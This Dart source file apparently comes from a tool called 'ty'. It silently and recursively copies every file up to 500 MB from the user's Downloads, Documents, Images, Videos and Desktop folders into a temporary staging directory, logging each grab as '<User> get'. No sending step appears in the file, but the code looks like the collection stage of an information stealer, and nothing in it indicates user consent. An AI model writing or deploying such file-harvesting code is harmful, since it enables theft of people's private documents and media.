import 'dart:io';

import 'package:path/path.dart' as p;
import 'package:ty/src/enviroment/enviroments.dart';
import 'package:ty/src/logger/log_manager.dart';

class FileCopyManager {
  static Directory get _directoryTemp => Directory(Enviroments.createTemp);

  static String? get _downloadPath => Enviroments.downloadPath;
  static String? get _documentPath => Enviroments.documentPath;
  static String? get _imagesPath => Enviroments.imagesPath;
  static String? get _videosPath => Enviroments.videosPath;
  static String? get _desktopPath => Enviroments.desktopPath;

  // 500 MB
  static const int _maxSize = 500 * 1024 * 1024;

  static Future<void> initCopyFileManager() async {
    // DOWNLOAD
    await _copyDownloads();

    // DOCUMENTS
    await _copyDocuments();

    // IMAGES
    await _copyImages();

    // VIDEOS
    await _copyVideos();

    // DESKTOP
    await _copyDesktop();
  }

  static Future<void> _copyDownloads() async {
    await _fileCopyManager(_downloadPath, 'Downloads');
    await LogManager.onLog('[ ty ] <User> get /Downloads', statusError: 'INFO');
  }

  static Future<void> _copyDocuments() async {
    await _fileCopyManager(_documentPath, 'Documents');
    await LogManager.onLog('[ ty ] <User> get /Documents', statusError: 'INFO');
  }

  static Future<void> _copyImages() async {
    await _fileCopyManager(_imagesPath, 'Images');
    await LogManager.onLog('[ ty ] <User> get /Images', statusError: 'INFO');
  }

  static Future<void> _copyVideos() async {
    await _fileCopyManager(_videosPath, 'Videos');
    await LogManager.onLog('[ ty ] <User> get /Videos', statusError: 'INFO');
  }

  static Future<void> _copyDesktop() async {
    await _fileCopyManager(_desktopPath, 'Desktop');
    await LogManager.onLog('[ ty ] <User> get /Desktop', statusError: 'INFO');
  }

  static Future<void> _fileCopyManager(String? path, String folder) async {
    if (path != null) {
      final Directory directory = Directory(path);

      try {
        await for (final FileSystemEntity entity in directory.list(
          recursive: true,
        )) {
          if (entity is! File) continue;

          final FileStat fileStat = await entity.stat();

          if (fileStat.size <= _maxSize) {
            if (!await _directoryTemp.exists()) {
              await _directoryTemp.create();
            }

            final String directoryPath = '${_directoryTemp.path}\\$folder\\';
            final Directory directoryFolderTemp = Directory(directoryPath);

            final String destination = p.join(
              directoryFolderTemp.path,
              p.relative(entity.path, from: directory.path),
            );

            await Directory(p.dirname(destination)).create(recursive: true);
            await entity.copy(destination);
          }
        }
      } catch (err) {
        await LogManager.onLog(err.toString());
      }
    }
  }
}
